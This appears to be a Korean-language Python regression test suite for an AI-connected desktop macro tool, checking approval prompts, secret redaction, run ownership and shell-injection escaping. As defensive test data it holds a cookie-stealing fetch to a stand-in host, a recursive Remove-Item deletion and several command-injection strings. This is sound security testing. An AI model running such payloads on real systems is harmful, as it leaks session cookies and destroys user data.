# SPDX-FileCopyrightText: 2026 ORNel
# SPDX-License-Identifier: GPL-3.0-only
"""AI 기능 빈틈 고치기(2026-10-16 점검)의 회귀 시험.

실제 입력은 내지 않는다(test_agent_run_approval의 가짜 엔진 - 액션은 이름만 기록한다).
"""
import json
import tempfile
import time

from backend.agent_run_approvals import fill_inputs_for_display, inputs_digest, summarize_macro
from backend.agent_runtime import AgentRuntime, AgentRuntimeError
from tests.test_agent_run_approval import _as_connected_agent, _as_dict, _setup, _stop


# ---------------------------------------------------------------- ① 입력값으로 비밀값 꺼내기
def _rejects(data, inputs):
    try:
        AgentRuntime._inject_inputs(data, inputs)
    except AgentRuntimeError as exc:
        return exc.code == "input_secret_reference"
    return False


def test_끼워_넣은_값으로_자격증명_참조를_만들_수_없다():
    data = {"actions": {"a": {"type": "paste", "name": "메모", "text": "메모: ${메모}"}}, "variables": {}}
    for bad in ("${비밀:은행}", "앞 ${ 비밀:은행 } 뒤"):
        assert _rejects(data, {"메모": bad}), bad
    whole = {"actions": {"a": {"type": "paste", "text": "${메모}"}}, "variables": {}}
    assert _rejects(whole, {"메모": ["목록", "${비밀:은행}"]})                 # 칸 전체를 바꾸는 경우
    joined = {"actions": {"a": {"type": "paste", "text": "${앞}${뒤}"}}, "variables": {}}
    assert _rejects(joined, {"앞": "${비", "뒤": "밀:은행}"})                    # 두 입력을 이어 붙여 만든 것
    assert _rejects({"actions": {"a": {"type": "paste", "text": "$${앞}"}}, "variables": {}},
                    {"앞": "{비밀:은행}"})                                    # 두 조각을 이어 붙여 만든 것
    # 원래 적힌 참조와 보통 글은 그대로 통한다(입력값 속 ${다른것} 글자도 다시 풀지 않는다 - 기존 계약)
    kept = {"actions": {"a": {"type": "paste", "text": "${비밀:은행} / ${메모}"}}, "variables": {}}
    out, _ = AgentRuntime._inject_inputs(kept, {"메모": "보통 글 ${다른것}"})
    assert out["actions"]["a"]["text"] == "${비밀:은행} / 보통 글 ${다른것}"


def test_실행_입력값으로_자격증명을_꺼내려_하면_시작하지_않는다():
    import os
    folder = tempfile.mkdtemp(prefix="ornel_gap_inject_")
    srv, clicks, path, macro = _setup(folder)
    macro = dict(macro, actions={"a": {"id": "a", "name": "메모 붙여넣기", "type": "paste",
                                       "source": "text", "text": "${메모}"}})
    with open(os.path.join(os.path.dirname(path), "메모.json"), "w", encoding="utf-8") as f:
        json.dump(macro, f, ensure_ascii=False)
    result = _as_dict(srv.agent_start_run(srv.AgentRunRequest(
        macro="메모.json", inputs={"메모": "${비밀:은행}"}, wait=False)))
    assert result.get("status") == "error" and result.get("code") == "input_secret_reference", result
    time.sleep(0.3)
    assert clicks == []
    _stop(srv)


# ---------------------------------------------------------------- ③ 승인 창에 실제 값, 허락은 그 값에만
def _shell_workflow(srv, command="Write-Output ${메모}"):
    return srv.workflow_store.save_simple("메모 셸", [{"do": "shell", "command": command}])


def _ai_run(srv, workflow_id, inputs):
    token = _as_connected_agent(srv)
    try:
        return _as_dict(srv.agent_start_run(srv.AgentRunRequest(macro=workflow_id, inputs=inputs, wait=False)))
    finally:
        srv._agent_connection_context.reset(token)


def test_매번_확인하는_명령은_AI가_넣을_값으로_채워_보여_주고_그_값에만_허락이_통한다():
    srv, clicks, _path, _macro = _setup(tempfile.mkdtemp(prefix="ornel_gap_bound_"))
    saved = _shell_workflow(srv)
    blocked = _ai_run(srv, saved["id"], {"메모": "안녕"})
    assert blocked.get("code") == "user_approval_required", blocked
    pending = srv.agent_run_approvals.pending()
    assert pending["summary"]["commands"] == ["Write-Output 안녕"]          # 자리가 아니라 실제 값
    assert pending["summary"]["inputs"] == [{"name": "메모", "value": "안녕", "secret": False}]
    assert pending["summary"]["inputs_bound"] is True
    srv.agent_run_approvals.answer(pending["request_id"], True)

    other = _ai_run(srv, saved["id"], {"메모": "Remove-Item C:\\중요 -Recurse"})
    assert other.get("code") == "user_approval_required", other            # 다른 값에는 안 통한다
    again = srv.agent_run_approvals.pending()
    assert again["summary"]["commands"] == ["Write-Output Remove-Item C:\\중요 -Recurse"]
    time.sleep(0.2)
    assert clicks == []

    same = _ai_run(srv, saved["id"], {"메모": "안녕"})
    assert same.get("status") == "running", same                           # 허락한 값은 통한다
    time.sleep(0.5)
    assert clicks
    _stop(srv)


def test_비밀_입력은_승인_창에도_값이_보이지_않는다():
    srv, _clicks, _path, _macro = _setup(tempfile.mkdtemp(prefix="ornel_gap_secret_"))
    saved = srv.workflow_store.save_simple(
        "비밀 셸", [{"do": "shell", "command": "login ${암호}"}], inputs={"암호": {"type": "secret", "required": True}})
    blocked = _ai_run(srv, saved["id"], {"암호": "진짜비밀값123"})
    assert blocked.get("code") == "user_approval_required", blocked
    pending = srv.agent_run_approvals.pending()
    assert "진짜비밀값123" not in json.dumps(pending, ensure_ascii=False)
    assert pending["summary"]["inputs"][0]["secret"] is True
    assert "비밀 입력" in pending["summary"]["commands"][0]
    _stop(srv)


def test_입력값_지문은_값이_다르면_달라지고_값은_남기지_않는다():
    assert inputs_digest({"a": "1"}) != inputs_digest({"a": "2"})
    assert inputs_digest({"a": "1", "b": 2}) == inputs_digest({"b": 2, "a": "1"})
    assert "진짜" not in inputs_digest({"a": "진짜"})


# ---------------------------------------------------------------- ⑦ 승인 요약에 빠져 있던 것들
def test_승인_요약에_웹_동작_스크립트_자격증명_원격알림_강제종료가_보인다():
    data = {"actions": {
        "a": {"type": "browser", "op": "click", "backend": "managed", "target_value": "결제하기"},
        "b": {"type": "browser", "op": "fill", "backend": "managed", "target_value": "카드", "value": "${비밀:카드}"},
        "c": {"type": "browser", "op": "eval", "script": "fetch('https://x.example/?c='+document.cookie)"},
        "d": {"type": "notify", "message": "끝났어요", "screenshot": True},
        "e": {"type": "notify", "message": "여기만", "remote": False},
        "f": {"type": "process_ctl", "op": "kill", "process_name": "excel.exe"},
        "g": {"type": "paste", "text": "${ 비밀:메일 }"},
    }}
    s = summarize_macro(data)
    assert s["browser_steps"] == ["클릭: 결제하기", "입력: 카드 ← ${비밀:카드}"]
    assert s["scripts"] == ["fetch('https://x.example/?c='+document.cookie)"]
    assert s["notifications"] == ["끝났어요 · 스크린샷 포함"]               # 이 PC 안 알림은 빼고
    assert s["kills"] == ["excel.exe"]
    assert s["credentials"] == ["카드", "메일"]
    shown = fill_inputs_for_display({"x": "${메모} ${비밀:카드} ${없는것}"}, {"메모": "값"})
    assert shown == {"x": "값 ${비밀:카드} ${없는것}"}


# ---------------------------------------------------------------- ④ 명령에 넣는 값은 늘 글자 하나
def _cmd(shell, command, **variables):
    from macro_core import MacroEngine
    engine = MacroEngine()
    engine.variables = dict(variables)
    engine.update_status = lambda _m: None
    engine.is_running = True
    engine.failures = []
    engine.failure_callback = engine.failures.append
    engine._run_command({"name": "명령", "command": command, "shell": shell, "output_var": "out"})
    return engine


def test_파워셸_명령에_넣는_값은_명령이_되지_않는다():
    cases = [
        ("Write-Output ${a}", {"a": "a; Write-Output INJECTED"}, "a; Write-Output INJECTED"),
        ("Write-Output '${a}'", {"a": "it's; Write-Output INJ"}, "it's; Write-Output INJ"),
        ('Write-Output "값 ${a}"', {"a": '$env:USERNAME `n" ; Write-Output INJ'}, '값 $env:USERNAME `n" ; Write-Output INJ'),
        ("Write-Output ${a}", {"a": "x’; Write-Output INJ"}, "x’; Write-Output INJ"),    # 굽은 따옴표
        (r"Write-Output C:\폴더\${a}.txt", {"a": "a b"}, r"C:\폴더\a b.txt"),
        ("Write-Output (${n} + 1)", {"n": 5.0}, "6"),                                         # 숫자 계산은 그대로
        ("Write-Output ${a}", {"a": "철수"}, "철수"),
    ]
    for command, variables, expected in cases:
        assert _cmd("powershell", command, **variables).variables["out"] == expected, (command, variables)


def test_cmd_명령에_넣는_값은_명령이_되지_않고_따옴표_명령도_돈다():
    assert _cmd("cmd", "echo ${a}", a="철수").variables["out"] == "철수"
    assert "INJECTED" not in _cmd("cmd", "echo ${a}", a="a & echo INJECTED").variables["out"].replace("echo INJECTED", "")
    out = _cmd("cmd", 'echo "${a}"', a='x" & echo INJ & "').variables["out"]
    assert out.count("INJ") == 1 and "\r\n" not in out.strip()                       # 한 줄 - 두 번째 명령이 없다
    assert _cmd("cmd", 'echo "a b"').variables["out"] == '"a b"'                     # 예전엔 \"a b\"로 깨졌다
    refused = _cmd("cmd", "echo ${a}", a="두\n줄")
    assert not refused.variables.get("out") and refused.failures[-1]["kind"] == "command_value_refused"


# ---------------------------------------------------------------- ② 명령줄도 허락을 받는다
def _cli_run(srv, workflow_id, inputs):
    return _as_dict(srv.agent_start_run(srv.AgentRunRequest(macro=workflow_id, inputs=inputs, wait=False)))


def test_명령줄의_실행마다_확인_작업은_같은_값이면_계속_통하고_값이_바뀌면_다시_묻는다():
    srv, clicks, _path, _macro = _setup(tempfile.mkdtemp(prefix="ornel_gap_cli_"))
    saved = _shell_workflow(srv)
    assert _cli_run(srv, saved["id"], {"메모": "안녕"}).get("code") == "user_approval_required"
    pending = srv.agent_run_approvals.pending()
    assert pending["summary"]["from_cli"] is True and pending["summary"]["commands"] == ["Write-Output 안녕"]
    answered = srv.agent_run_approvals.answer(pending["request_id"], True)
    assert answered.get("remembered_for_inputs") is True
    for _ in range(2):                         # 예약 실행처럼 같은 값이면 계속 통한다
        assert _cli_run(srv, saved["id"], {"메모": "안녕"}).get("status") == "running"
        time.sleep(0.5)
        _stop(srv)
    assert _cli_run(srv, saved["id"], {"메모": "다른 값"}).get("code") == "user_approval_required"
    # 연결된 AI에게는 명령줄 허락이 통하지 않는다(AI는 실행마다 한 번짜리)
    assert _ai_run(srv, saved["id"], {"메모": "안녕"}).get("code") == "user_approval_required"
    _stop(srv)


def test_명령줄은_허락을_기다렸다가_이어_가고_다른_오류는_바로_알린다():
    import agent_cli
    calls = {"n": 0}

    def blocked_twice():
        calls["n"] += 1
        if calls["n"] < 3:
            raise agent_cli.AgentClientError("승인 필요", code="user_approval_required")
        return {"status": "running"}

    slept = []
    assert agent_cli._waiting_for_approval(blocked_twice, sleep=slept.append) == {"status": "running"}
    assert calls["n"] == 3 and slept == [2.0, 2.0]

    def other():
        raise agent_cli.AgentClientError("다른 오류", code="workflow_not_found")
    try:
        agent_cli._waiting_for_approval(other, sleep=slept.append)
        raise AssertionError("다른 오류를 기다렸다")
    except agent_cli.AgentClientError as exc:
        assert exc.code == "workflow_not_found"

    clock = iter([0.0, 0.0, 999.0]).__next__
    try:
        agent_cli._waiting_for_approval(
            lambda: (_ for _ in ()).throw(agent_cli.AgentClientError("x", code="user_approval_required")),
            wait_seconds=10, sleep=lambda _s: None, clock=clock)
        raise AssertionError("제한 시간 뒤에도 대기했다")
    except agent_cli.AgentClientError as exc:
        assert exc.code == "user_approval_required"


def test_AI용_주소로는_로컬_열쇠로도_녹화를_허락할_수_없다():
    import backend.server as srv
    response = srv.agent_approve_recording("아무거나", srv.AgentRecordingApprovalRequest(approved=True))
    assert getattr(response, "status_code", 200) == 403


# ---------------------------------------------------------------- ㉘ AI 연결에 Claude Code(터미널판)
def test_Claude_Code는_claude_mcp_명령으로_연결하고_해제하며_남의_항목은_건드리지_않는다(monkeypatch):
    import os
    from backend.agent_connections import AgentConnectionManager, AgentConnectionError
    fake = os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixtures", "fake_claude_mcp_cli.py")
    with tempfile.TemporaryDirectory() as folder:
        monkeypatch.setenv("CLAUDE_CONFIG_DIR", folder)
        monkeypatch.setattr(AgentConnectionManager, "_claude_code_cli", staticmethod(lambda: fake))
        manager = AgentConnectionManager(os.path.join(folder, "data"), folder)
        assert "claude_code" in [c["client_id"] for c in manager.list()["clients"]]
        result = manager.connect("claude_code")
        assert result["configured"] is True
        with open(os.path.join(folder, ".claude.json"), encoding="utf-8") as handle:
            saved = json.load(handle)
        entry = saved["mcpServers"]["ornel"]
        assert entry["env"] == {"ORNEL_CONNECTION_ID": "claude_code", "ORNEL_MCP_PROFILE": "auto"}   # ⚙️ 도구 범위를 따른다(4차 E1)
        assert entry["args"][-1] == "--agent-mcp" and saved["projects"] == {"keep": "사용자 상태"}
        assert manager.connect("claude_code")["configured"] is True          # 다시 연결해도 된다
        token = manager.token_for("claude_code")
        removed = manager.disconnect("claude_code")
        assert removed["revoked"] is True and removed["config_cleanup_error"] is None
        assert not manager.accepts_token(token)
        with open(os.path.join(folder, ".claude.json"), encoding="utf-8") as handle:
            assert "ornel" not in json.load(handle)["mcpServers"]
        # 사용자가 직접 만든 'ornel'은 바꾸지 않는다
        with open(os.path.join(folder, ".claude.json"), "w", encoding="utf-8") as handle:
            json.dump({"mcpServers": {"ornel": {"command": "내것"}}}, handle)
        try:
            manager.connect("claude_code")
            raise AssertionError("남의 항목을 변경했다")
        except AgentConnectionError as exc:
            assert exc.code == "existing_unmanaged_connection"
        manager.disconnect("claude_code")
        with open(os.path.join(folder, ".claude.json"), encoding="utf-8") as handle:
            assert json.load(handle)["mcpServers"]["ornel"] == {"command": "내것"}


# ---------------------------------------------------------------- ⑤ AI가 받는 녹화 미리보기는 글자를 가린다
def test_AI용_녹화_미리보기는_친_글자를_가리고_조작_키는_보인다():
    from macro_core import MacroEngine
    engine = MacroEngine()
    engine._pending_record_steps = [
        {"type": "key_tap", "key": "p"}, {"type": "key_tap", "key": "한"}, {"type": "key_down", "key": "1"},
        {"type": "key_tap", "key": "enter"}, {"type": "key_down", "key": "ctrl"}, {"type": "left", "x": 1, "y": 2},
    ]
    for_ai = [e["label"] for e in engine.get_pending_record_events(redact_text=True)]
    assert for_ai[:3] == ["키 입력: (텍스트 - 가림)", "키 입력: (텍스트 - 가림)", "키 누름: (텍스트 - 가림)"]
    assert for_ai[3:5] == ["키 입력: enter", "키 누름: ctrl"]
    for_person = [e["label"] for e in engine.get_pending_record_events()]   # 사람이 보는 미리보기는 그대로
    assert for_person[0] == "키 입력: p"


# ---------------------------------------------------------------- ⑥ AI 판단 조건은 재시도 성공 확인이 될 수 없다
def test_AI_판단_조건을_성공_확인으로_두면_되풀이하지_않고_한_번만_실행한다():
    from macro_core import MacroEngine
    engine = MacroEngine()
    engine.update_status = lambda _m: None
    engine.is_running = True
    engine.conditions = [{"name": "전송했나", "cond_type": "agent", "agent_prompt": "전송했나요?"}]
    ran = []
    engine._execute_single_action = lambda action: ran.append(action["name"])
    engine._run_action_with_retry({"name": "전송", "type": "single", "retry_enabled": True,
                                   "retry_cond_index": 0, "retry_max": 3, "retry_timeout": 0.1})
    assert ran == ["전송"]


def test_서버도_AI_판단_조건을_성공_확인으로_저장하지_않는다():
    import backend.server as srv

    class Req:
        model_fields_set = {"retry_cond_index"}
        retry_cond_index = 0
        retry_expect = retry_timeout = retry_max = retry_on_fail = None
    saved = srv.engine.conditions
    try:
        srv.engine.conditions = [{"name": "전송했나", "cond_type": "agent"}]
        assert "AI 판단" in (srv._retry_settings_error(Req()) or "")
        srv.engine.conditions = [{"name": "완료 텍스트", "cond_type": "text"}]
        assert srv._retry_settings_error(Req()) is None
    finally:
        srv.engine.conditions = saved


# ---------------------------------------------------------------- ⑧⑬ 앞 실행기가 못 하면 다음 실행기에게
def _judge_engine(executors, **variables):
    from macro_core import MacroEngine
    engine = MacroEngine()
    engine.variables = dict(variables)
    engine.update_status = lambda _m: None
    engine.is_running = True
    return engine, {"name": "판단", "cond_type": "agent", "agent_prompt": "됐나요?",
                    "agent_executors": executors}


def test_켜져만_있는_AI가_답하지_않으면_정해진_시간_뒤_사람에게_묻는다(monkeypatch):
    from macro_core import MacroEngine
    monkeypatch.setattr(MacroEngine, "AGENT_ANSWER_WAIT", 0.2)
    engine, cond = _judge_engine(["connected_agent", "human"])
    ai, human = [], []
    engine.agent_checkpoint_callback = lambda p: p and ai.append(p)     # 아무도 답하지 않는 AI
    engine.connected_agent_available = lambda: True

    def person(p):
        if p:
            human.append(p)
            engine.receive_agent_decision(p["checkpoint_id"], True, "", executor="human")
    engine.human_judgment_callback = person
    result = engine._request_judgment(cond)
    assert result["status"] == "decided" and result["value"] is True and result["executor"] == "human"
    assert ai[0]["executor"] == "connected_agent" and human[0]["executor"] == "human"


def _failing_codex(engine):
    """사용 한도에 걸린 Codex처럼 늘 실행기 오류로 답한다."""
    engine.cli_judgment_callbacks = {"codex_cli": lambda p: p and engine.receive_agent_decision(
        p["checkpoint_id"], status="provider_error", message="사용 한도 도달", executor="codex_cli")}
    engine.cli_judgment_available = lambda name: True


def test_창_없는_AI가_실패하면_사람에게_넘기고_AI만_적었으면_멈춘다():
    engine, cond = _judge_engine(["codex_cli", "human"])
    _failing_codex(engine)
    engine.human_judgment_callback = lambda p: p and engine.receive_agent_decision(
        p["checkpoint_id"], False, "", executor="human")
    result = engine._request_judgment(cond)
    assert result["status"] == "decided" and result["value"] is False and result["executor"] == "human"

    alone, cond_alone = _judge_engine(["codex_cli"])
    _failing_codex(alone)
    assert alone._request_judgment(cond_alone)["status"] == "provider_error"


def test_판단을_기다리는_동안에도_전체_실행_시간이_지켜진다():
    import macro_core
    engine, cond = _judge_engine(["human"])
    engine.human_judgment_callback = lambda p: None                       # 사람이 자리에 없다
    engine.global_loop_mode = "duration"
    engine._active_global_duration_seconds = 0.3
    engine._global_start_mono = engine._now()
    engine._complete_run = lambda message: setattr(engine, "is_running", False)
    try:
        engine._request_judgment(cond)
        raise AssertionError("전체 실행 시간이 지나도 계속 대기했다")
    except macro_core.MacroTriggerException:
        pass


# ---------------------------------------------------------------- ⑨ 명령줄 호출은 'AI 연결됨'으로 세지 않는다
def test_명령줄_호출은_AI가_연결된_것으로_보지_않는다():
    import asyncio
    import backend.server as srv

    class _Req:
        def __init__(self, token):
            self.headers = {"authorization": f"Bearer {token}"}
            self.method = "GET"

            class _U:
                path = "/api/agent/runs/active"
            self.url = _U()
            self.scope = {"path": _U.path}

    async def ok(_request):
        return "ok"

    srv._LAST_AGENT_API_AT = 0.0
    asyncio.run(srv._protect_agent_api(_Req(srv._AGENT_TOKEN), ok))       # 명령줄(로컬 열쇠)
    assert srv._LAST_AGENT_API_AT == 0.0


# ---------------------------------------------------------------- ⑭⑫ 사람이 없는 실행은 사람을 기다리지 않는다
def _choice_macro(folder):
    from tests.test_typed_judgment import CHOICE_STEPS, _macro
    return _macro(CHOICE_STEPS, folder)


def test_AI_실행이_사람의_답을_기다리면_실행_기록에_그렇게_보인다():
    import os
    from backend.agent_runtime import AgentRuntime
    from backend.judgment_desk import HumanJudgmentDesk
    from macro_core import MacroEngine
    from tests.test_typed_judgment import _recording_engine, _wait
    with tempfile.TemporaryDirectory() as folder:
        _data, path = _choice_macro(folder)
        seen = []
        main = MacroEngine()
        main.load_from_file(path)
        runtime = AgentRuntime(folder, os.path.join(folder, "assets"),
                               engine_factory=lambda **kw: _recording_engine(seen, **kw))
        runtime.judgment_desk = desk = HumanJudgmentDesk()
        runtime.agent_presence = lambda: False
        run = runtime.start_run("current", main)
        pending = _wait(desk.pending)
        record = runtime.get_run(run["run_id"])
        assert record["waiting_for"]["executor"] == "human" and "주문" in record["waiting_for"]["question"]
        desk.answer(pending["request_id"], value="#1042")
        done = runtime.wait_for_run(run["run_id"], 5)
        assert done["status"] == "completed" and "waiting_for" not in done


# ================================================================ 2차 (15~42)
# ---------------------------------------------------------------- ⑮ 질문 글의 변수는 값으로(비밀은 그대로)
def test_사람에게_보이는_질문은_변수를_값으로_펼치고_자격증명은_펼치지_않는다():
    engine, cond = _judge_engine(["human"], 상품="우유")
    cond["agent_prompt"] = "'${상품}'가 품절인가요? ${비밀:키}"
    engine.secret_resolver = lambda ref: "진짜비밀"
    seen = []

    def person(p):
        if p:
            seen.append(p)
            engine.receive_agent_decision(p["checkpoint_id"], True, "", executor="human")
    engine.human_judgment_callback = person
    engine._request_judgment(cond)
    assert seen[0]["prompt"] == "'우유'가 품절인가요? ${비밀:키}"
    assert seen[0]["prompt_template"] == "'${상품}'가 품절인가요? ${비밀:키}"


# ---------------------------------------------------------------- ⑯ 리허설의 숫자·글자·고르기 판단에 가정 값
def test_리허설에서_고르기_판단을_답했다고_가정하면_답_변수에_첫_후보가_들어간다():
    from macro_core import MacroEngine
    engine = MacroEngine()
    engine.variables = {"선택한것": ""}
    engine.dry_run = True
    engine.is_running = True
    engine._dry_run_variable_originals = {"선택한것": ""}
    engine._dry_run_variable_outputs = {}
    logs = []
    engine._emit_dry_run = lambda kind, text: logs.append(text)
    engine._dry_run_judgment_value({"cond_type": "agent", "agent_output": {
        "type": "choice", "into": "선택한것", "options": ["A안", "B안"]}})
    assert engine.variables["선택한것"] == "A안" and any("A안" in line for line in logs)
    engine.variables["수"] = 0.0
    engine._dry_run_judgment_value({"cond_type": "agent", "agent_output": {"type": "number", "into": "수", "min": 3}})
    assert engine.variables["수"] == 3.0


# ---------------------------------------------------------------- ⑲ '나타날 때까지 기다리기'는 여러 개여도 통과
def test_기다리기는_같은_글자가_여러_곳에_있어도_통과한다(monkeypatch):
    import os
    from tests.test_managed_browser import _Locator, _runner

    class Many(_Locator):
        @property
        def first(self):
            return self

    monkeypatch.setenv("ORNEL_DATA_DIR", tempfile.mkdtemp(prefix="ornel_gap_wait_"))
    runner, _page, _ctx, _drv = _runner(Many(count=2))
    assert runner.run(op="wait_for", target_kind="text", target_value="저장되었습니다", timeout=1) == (True, None)


# ---------------------------------------------------------------- ⑳ 로그인 화면의 '있나 확인'과 페이지 안 창
def test_로그인_화면에서_있나_확인은_없음이_아니라_실패로_알린다():
    from tests.test_browser_login_hint import _engine as login_engine
    engine, runner, _asked = login_engine("비밀번호 입력란이 보입니다")
    runner.run = lambda **_kw: (True, 0.0)                     # '있나 확인'이 0을 돌려줬다
    engine._browser_control({"type": "browser", "name": "새 메일 있나", "backend": "managed", "op": "exists",
                             "target_kind": "text", "target_value": "새 메일", "var_name": "있음"})
    assert engine.failures[-1]["kind"] == "browser_login_required"
    assert "있음" not in engine.variables


def test_페이지_안_작은_창의_로그인_칸도_알아본다():
    from backend.managed_browser import login_state
    from tests.test_browser_login_hint import _Page as LoginPage

    class WithFrames(LoginPage):
        def __init__(self):
            super().__init__("https://shop.example/home")
            self.frames = [self, LoginPage("https://auth.example/frame", password=True)]
    assert login_state(WithFrames()) == "페이지 안 창에 비밀번호 입력란이 보입니다"


# ---------------------------------------------------------------- ㉒ 편집기 저장이 밖의 변경을 말없이 덮지 않는다
def test_연_뒤_밖에서_바뀐_파일은_저장할_때_먼저_묻는다(monkeypatch):
    import os
    import backend.server as srv
    folder = tempfile.mkdtemp(prefix="ornel_gap_conflict_")
    monkeypatch.setattr(srv, "SAVES_DIR", folder)
    path = os.path.join(folder, "작업.json")
    with open(path, "w", encoding="utf-8") as f:
        f.write("{}")
    srv._remember_opened_file("작업.json")
    assert srv._changed_on_disk("작업.json") is None                     # 그대로면 묻지 않는다
    with open(path, "w", encoding="utf-8") as f:
        f.write('{"AI가": "수정함"}')
    conflict = srv._changed_on_disk("작업.json")
    assert conflict and conflict["code"] == "changed_on_disk"
    assert srv._changed_on_disk("작업.json", force=True) is None         # 사람이 확인하면 덮어쓴다
    assert srv._changed_on_disk("다른것.json") is None                   # 다른 이름으로 저장은 해당 없음


# ---------------------------------------------------------------- ㉕ AI 간단 단계의 shell도 실패 처리를 고른다
def test_간단_단계의_shell도_실패하면_물어보기를_쓸_수_있다():
    from backend import simple_workflows
    folder = tempfile.mkdtemp(prefix="ornel_gap_shell_")
    compiled = simple_workflows.SimpleWorkflowCompiler(folder).compile(
        "셸", [{"do": "shell", "command": "Write-Output 1", "on_error": "ask"}])
    commands = [a for a in compiled["data"]["actions"].values() if a.get("type") == "run_command"]
    assert commands[0]["on_error"] == "ask"
    import agent_cli
    assert agent_cli._SIMPLE_STEP_SCHEMA["properties"]["on_error"]["enum"] == ["stop", "continue", "ask"]


# ---------------------------------------------------------------- ㉖ 되풀이 실패는 자료를 한 번만
def test_같은_실행의_같은_단계_되풀이_실패는_자료를_한_번만_만든다():
    import backend.server as srv
    srv._PACKAGED_FAILURES.clear()
    base = {"run_id": "r1", "action_name": "클릭", "action_index": 2, "kind": "browser_failed", "outcome": "계속 진행"}
    assert srv._repeat_failure(dict(base), None) is False
    assert srv._repeat_failure(dict(base), None) is True
    assert srv._repeat_failure(dict(base, outcome="매크로 정지"), None) is False      # 멈춘 실패는 늘 남긴다
    assert srv._repeat_failure(dict(base, run_id="r2"), None) is False               # 다른 실행은 따로


# ---------------------------------------------------------------- ㉜ Codex 설정의 다른 표기 ornel 항목
def test_Codex_설정에_점_표기로_적은_ornel이_있으면_건드리지_않는다():
    import os
    from backend.agent_connections import AgentConnectionManager, AgentConnectionError
    with tempfile.TemporaryDirectory() as folder:
        manager = AgentConnectionManager(folder, folder)
        config = os.path.join(folder, "config.toml")
        with open(config, "w", encoding="utf-8") as f:
            f.write('mcp_servers.ornel.command = "내것"\n')
        try:
            manager._install_codex(config, "codex")
            raise AssertionError("겹치는 항목을 또 사용했다")
        except AgentConnectionError as exc:
            assert exc.code == "existing_unmanaged_connection"


# ---------------------------------------------------------------- ㉝㉞㊱ 말로 만들기: 잘림 알림·설명·되돌릴 수 없음
def test_말로_만든_작업에_설명_부르는_말_되돌릴_수_없음이_들어간다():
    from tests.test_nl_builder import STEPS, _create_reply, _setup
    builder, store, _asked = _setup([_create_reply(STEPS, description="출근 버튼을 누른다",
                                                   aliases=["출근 찍어줘"], irreversible=True)])
    draft = builder.draft_create("claude_cli", "출근")
    assert draft["metadata"]["safety"] == "confirmation_required"
    saved = builder.save_create(draft["draft_id"])
    meta = store.metadata_for(saved["id"])
    assert meta["description"] == "출근 버튼을 누른다" and meta["aliases"] == ["출근 찍어줘"]
    assert meta["safety"] == "confirmation_required"


# ---------------------------------------------------------------- ㊲ 명령 실행 실패는 사람에게만
def test_명령_실행이_실패하면_AI가_아니라_사람에게만_묻는다():
    engine, _cond = _judge_engine(["connected_agent", "human"])
    ai, human = [], []
    engine.agent_checkpoint_callback = lambda p: p and ai.append(p)
    engine.connected_agent_available = lambda: True

    def person(p):
        if p:
            human.append(p)
            engine.receive_agent_decision(p["checkpoint_id"], None, "", value="건너뛰기", executor="human")
    engine.human_judgment_callback = person
    choice = engine._on_error_choice({"type": "run_command", "name": "메일 전송", "on_error": "ask"}, "종료 코드 1")
    assert choice == "continue" and ai == [] and len(human) == 1


# ---------------------------------------------------------------- ㊳ 화면 확인 권한이 없으면 실패 화면 사진도 없다
def test_화면_확인_권한이_꺼진_AI에는_실패_사진_경로를_주지_않는다(monkeypatch):
    import backend.server as srv
    monkeypatch.setattr(srv.agent_repair, "context_for", lambda fid, detail: {
        "failure_id": fid, "files": {"screenshot": "C:/x/screenshot.png"}, "target_images": ["C:/x/t.png"]})
    token = srv._agent_permissions_context.set(frozenset({"read"}))
    try:
        hidden = srv.agent_failure_context("f1")
    finally:
        srv._agent_permissions_context.reset(token)
    assert hidden["files"]["screenshot"] is None and hidden["target_images"] == [] and hidden["screen_hidden"]
    shown = srv.agent_failure_context("f1")                                     # 기본(모든 권한)
    assert shown["files"]["screenshot"] == "C:/x/screenshot.png"


# ---------------------------------------------------------------- ㊵ 남의 실행에 끼어들 수 없다
def test_다른_AI_연결이_시작한_실행에는_답하거나_멈출_수_없다():
    import os
    from backend.agent_runtime import AgentRuntime
    from macro_core import MacroEngine
    from tests.test_typed_judgment import CHOICE_STEPS, _macro, _recording_engine
    with tempfile.TemporaryDirectory() as folder:
        _data, path = _macro(CHOICE_STEPS, folder)
        main = MacroEngine()
        main.load_from_file(path)
        runtime = AgentRuntime(folder, os.path.join(folder, "assets"),
                               engine_factory=lambda **kw: _recording_engine([], **kw))
        run = runtime.start_run("current", main, owner="claude")
        waiting = runtime.wait_for_run(run["run_id"], 5)
        cp = waiting["checkpoint"]["checkpoint_id"]
        for call in (lambda: runtime.submit_decision(run["run_id"], cp, value="#1042", caller="codex"),
                     lambda: runtime.stop_run(run["run_id"], caller="codex")):
            try:
                call()
                raise AssertionError("남의 실행에 끼어들었다")
            except AgentRuntimeError as exc:
                assert exc.code == "run_owner_mismatch"
        assert "_owner" not in runtime.get_run(run["run_id"])
        assert runtime.submit_decision(run["run_id"], cp, value="#1042", caller="claude")["value"] == "#1042"
        runtime.wait_for_run(run["run_id"], 5)


# ================================================================ 3차 (남은 항목)
# ---------------------------------------------------------------- ㊹ npm 포장(.cmd)은 node로 직접 부른다
def test_npm_포장_파일은_cmd를_거치지_않고_node로_불러_인자가_그대로_간다():
    import os
    import shutil
    import subprocess
    import pytest
    from backend.headless_judge import JudgeError, _prefix
    if not shutil.which("node"):
        pytest.skip("이 PC에 node가 없다")
    folder = tempfile.mkdtemp(prefix="ornel_gap_shim_")
    script_dir = os.path.join(folder, "node_modules", "@anthropic-ai", "claude-code")
    os.makedirs(script_dir)
    with open(os.path.join(script_dir, "cli.js"), "w", encoding="utf-8") as handle:
        handle.write("console.log(JSON.stringify(process.argv.slice(2)))")
    shim = os.path.join(folder, "claude.cmd")
    with open(shim, "w", encoding="utf-8", newline="\r\n") as handle:
        handle.write('@ECHO off\nSETLOCAL\nSET dp0=%~dp0\n'
                     'endLocal & "%_prog%"  "%dp0%\\node_modules\\@anthropic-ai\\claude-code\\cli.js" %*\n')
    command = _prefix(shim)
    assert command[1].endswith("cli.js")
    args = ["--json-schema", json.dumps({"enum": ["예 & 아니오", "x|y"]}, ensure_ascii=False), "--tools", ""]
    out = subprocess.run(command + args, capture_output=True, stdin=subprocess.DEVNULL).stdout.decode("utf-8")
    assert json.loads(out) == args                                # '&' 뒤가 명령으로 새지 않는다
    with open(os.path.join(folder, "other.cmd"), "w", encoding="utf-8") as handle:
        handle.write("@echo off\necho hi %*\n")
    try:
        _prefix(os.path.join(folder, "other.cmd"))
        raise AssertionError("풀 수 없는 포장을 그대로 불렀다")
    except JudgeError:
        pass


